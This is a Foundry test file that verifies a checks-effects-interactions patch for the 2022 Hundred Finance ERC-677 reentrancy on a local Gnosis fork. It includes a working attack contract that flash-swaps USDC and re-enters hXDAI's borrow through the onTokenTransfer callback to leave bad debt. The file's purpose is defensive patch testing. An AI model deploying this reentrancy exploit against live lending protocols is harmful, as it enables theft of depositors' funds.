// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Hundred Finance (Gnosis, March 2022) ERC-677 reentrancy.
//
// The fix (patch/fix.diff): CErc20Delegate.borrowFresh() writes accountBorrows/totalBorrows
// BEFORE doTransferOut(), and redeemFresh() writes totalSupply/accountTokens before its
// transfer (Checks-Effects-Interactions, as upstream Compound later shipped). The patched
// runtime in patch/runtime/<address>.hex is the patched source compiled with the on-chain
// settings by crypto-training's scripts/build-poc-patch.mjs; it is etched over the hUSDC
// implementation (0xfcd8...d64d) the hUSDC delegator delegates to, and it is the same code
// the EVM Playground runs in "Patched" mode.
//
// Harm measured: the native XDAI the hXDAI market lends to the re-entrant borrow and the
// attacker's resulting shortfall (bad debt). The attacker's USDC balance is NOT a measure of
// the harm in this PoC: like the original test contract (Forge's default 2^96-1 wei balance),
// the attack contract holds ~79.2 billion XDAI of seed, which it dumps into Curve for all of
// the pool's USDC whether or not the over-borrow succeeds.
//
// Run: _shared/run_poc.sh 2022-03-HundredFinance_exp --match-path test/HundredFinance_patch.sol -vv

interface IHToken {
    function mint(uint256 amount) external returns (uint256);
    function borrow(uint256 amount) external returns (uint256);
    function repayBorrow(uint256 amount) external returns (uint256);
    function redeem(uint256 redeemTokens) external returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
    function borrowBalanceStored(address account) external view returns (uint256);
    function totalBorrows() external view returns (uint256);
    function comptroller() external view returns (address);
}

interface IHComptroller {
    function enterMarkets(address[] calldata cTokens) external returns (uint256[] memory);
    function getAccountLiquidity(address account) external view returns (uint256, uint256, uint256);
}

interface IHundredCurve {
    function exchange(int128 i, int128 j, uint256 _dx, uint256 _min_dy) external;
}

interface IWxdai {
    function deposit() external payable;
}

IERC20 constant H_USDC = IERC20(0xDDAfbb505ad214D7b80b1f830fcCc89B60fb7A83);
IERC20 constant H_WXDAI = IERC20(0xe91D153E0b41518A2Ce8Dd3D7944Fa863463a97d);
address constant HUSD = 0x243E33aa7f6787154a8E59d3C27a66db3F8818ee; // hUSDC delegator
address constant HUSD_IMPL = 0xfCD8570AD81e6c77b8D252bEbEBA62ed980BD64D; // CErc20Delegate (patched)
address constant HXDAI = 0x090a00A2De0EA83DEf700B5e216f87a5D4F394FE; // hXDAI (CEther)

/// The DeFiHackLabs attack from test/HundredFinance_exp.sol, moved into its own contract
/// (the same logic as the Playground's synthetic HundredFinanceDrain) so it can run against
/// both versions.
contract HundredAttacker {
    IHundredCurve constant curve = IHundredCurve(0x7f90122BF0700F9E7e1F688fe926940E8839F353);
    IUniswapV2Router constant router = IUniswapV2Router(payable(0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506));

    uint256 totalBorrowed;
    bool xdaiBorrowed;

    function run() external {
        IUniswapV2Factory factory = IUniswapV2Factory(router.factory());
        IUniswapV2Pair pair = IUniswapV2Pair(factory.getPair(address(H_WXDAI), address(H_USDC)));
        uint256 borrowAmount = H_USDC.balanceOf(address(pair)) - 1;
        pair.swap(
            pair.token0() == address(H_WXDAI) ? 0 : borrowAmount,
            pair.token0() == address(H_WXDAI) ? borrowAmount : 0,
            address(this),
            abi.encode("0x")
        );
    }

    function uniswapV2Call(address, uint256 _amount0, uint256 _amount1, bytes calldata) external {
        uint256 amountToken = _amount0 == 0 ? _amount1 : _amount0;
        totalBorrowed = amountToken;
        // deposit
        uint256 balance = H_USDC.balanceOf(address(this));
        H_USDC.approve(HUSD, balance);
        IHToken(HUSD).mint(balance);
        // borrow 90% back; its USDC transfer fires onTokenTransfer below
        IHToken(HUSD).borrow((totalBorrowed * 90) / 100);
        // swap all XDAI (seed + any borrowed XDAI) to USDC on Curve
        IWxdai(address(H_WXDAI)).deposit{value: address(this).balance}();
        H_WXDAI.approve(address(curve), H_WXDAI.balanceOf(address(this)));
        curve.exchange(0, 1, H_WXDAI.balanceOf(address(this)), 1);
        // repay the flash swap
        H_USDC.transfer(msg.sender, ((amountToken * 1000) / 997) + 1);
    }

    function onTokenTransfer(address _from, uint256, bytes memory) external {
        IUniswapV2Factory factory = IUniswapV2Factory(router.factory());
        address pair = factory.getPair(address(H_WXDAI), address(H_USDC));
        if (_from != pair && xdaiBorrowed == false) {
            xdaiBorrowed = true;
            IHToken(HXDAI).borrow(((totalBorrowed * 1e12) * 60) / 100);
        }
    }

    receive() external payable {}
}

contract HundredFinancePatchTest is Test {
    // The original test contract's XDAI balance (Forge's default 2^96-1 wei); the Playground
    // seeds its synthetic exploit with the same amount.
    uint256 constant SEED = 79_228_162_514_264_337_593_543_950_335;
    string constant PATCHED_RUNTIME = "patch/runtime/0xfcd8570ad81e6c77b8d252bebeba62ed980bd64d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8553", 21_120_319); // same fork as the PoC
        vm.label(HUSD, "hUSDC");
        vm.label(HUSD_IMPL, "CErc20Delegate");
        vm.label(HXDAI, "hXDAI");
    }

    function _applyPatch() internal {
        vm.etch(HUSD_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (HundredAttacker attacker, uint256 hxdaiBefore) {
        hxdaiBefore = HXDAI.balance;
        attacker = new HundredAttacker();
        vm.deal(address(attacker), SEED);
        attacker.run();
    }

    function _shortfall(address account) internal view returns (uint256 shortfall) {
        (,, shortfall) = IHComptroller(IHToken(HUSD).comptroller()).getAccountLiquidity(account);
    }

    /// Control: on the original code the re-entrant hXDAI borrow goes through and leaves bad debt.
    function test_vulnerable_reentrantBorrowLeavesBadDebt() public {
        (HundredAttacker attacker, uint256 hxdaiBefore) = _attack();
        uint256 lent = hxdaiBefore - HXDAI.balance;
        emit log_named_decimal_uint("vulnerable: XDAI lent by hXDAI", lent, 18);
        emit log_named_decimal_uint("vulnerable: attacker hXDAI debt", IHToken(HXDAI).borrowBalanceStored(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker hUSDC debt", IHToken(HUSD).borrowBalanceStored(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker shortfall (USD)", _shortfall(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", H_USDC.balanceOf(address(attacker)), 6);
        assertGt(lent, 1_000_000 ether, "hXDAI lends >1M XDAI to the re-entrant borrow");
        assertGt(_shortfall(address(attacker)), 0, "the attacker's position is under water");
    }

    /// Patched: the same attack runs, but hXDAI refuses the re-entrant borrow.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (HundredAttacker attacker, uint256 hxdaiBefore) = _attack();
        uint256 usdcDebt = IHToken(HUSD).borrowBalanceStored(address(attacker));
        emit log_named_decimal_uint("patched: hXDAI balance before", hxdaiBefore, 18);
        emit log_named_decimal_uint("patched: hXDAI balance after", HXDAI.balance, 18);
        emit log_named_decimal_uint("patched: attacker hXDAI debt", IHToken(HXDAI).borrowBalanceStored(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker hUSDC debt", usdcDebt, 6);
        emit log_named_decimal_uint("patched: attacker shortfall (USD)", _shortfall(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker USDC (seed swapped on Curve)", H_USDC.balanceOf(address(attacker)), 6);
        assertEq(HXDAI.balance, hxdaiBefore, "hXDAI keeps all its XDAI");
        assertEq(IHToken(HXDAI).borrowBalanceStored(address(attacker)), 0, "no XDAI debt");
        assertEq(_shortfall(address(attacker)), 0, "no bad debt");
        assertGt(usdcDebt, 0, "the legitimate 90% hUSDC borrow is recorded");
    }

    /// The patch keeps hUSDC working: supply, borrow, repay and redeem with correct accounting.
    function test_patched_supplyBorrowRepayRedeem() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 10_000e6;
        IUniswapV2Factory factory = IUniswapV2Factory(
            IUniswapV2Router(payable(0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506)).factory()
        );
        address pair = factory.getPair(address(H_WXDAI), address(H_USDC));
        vm.prank(pair);
        H_USDC.transfer(alice, amount);

        vm.startPrank(alice);
        address[] memory markets = new address[](1);
        markets[0] = HUSD;
        IHComptroller(IHToken(HUSD).comptroller()).enterMarkets(markets);
        H_USDC.approve(HUSD, type(uint256).max);
        assertEq(IHToken(HUSD).mint(amount), 0, "mint ok");
        uint256 hTokens = IHToken(HUSD).balanceOf(alice);
        assertGt(hTokens, 0, "hUSDC minted");

        uint256 totalBorrowsBefore = IHToken(HUSD).totalBorrows();
        assertEq(IHToken(HUSD).borrow(4_000e6), 0, "borrow ok");
        assertEq(H_USDC.balanceOf(alice), 4_000e6, "borrowed USDC received");
        assertEq(IHToken(HUSD).borrowBalanceStored(alice), 4_000e6, "debt recorded");
        assertEq(IHToken(HUSD).totalBorrows(), totalBorrowsBefore + 4_000e6, "totalBorrows updated");

        // A second borrow beyond the collateral limit is still rejected (error code, no transfer).
        assertGt(IHToken(HUSD).borrow(amount), 0, "over-borrow rejected");
        assertEq(H_USDC.balanceOf(alice), 4_000e6);

        assertEq(IHToken(HUSD).repayBorrow(4_000e6), 0, "repay ok");
        assertEq(IHToken(HUSD).borrowBalanceStored(alice), 0, "debt cleared");

        assertEq(IHToken(HUSD).redeem(hTokens), 0, "redeem ok");
        assertEq(IHToken(HUSD).balanceOf(alice), 0, "hUSDC burned");
        assertApproxEqAbs(H_USDC.balanceOf(alice), amount, 1, "USDC back (rounding)");
        vm.stopPrank();
    }
}
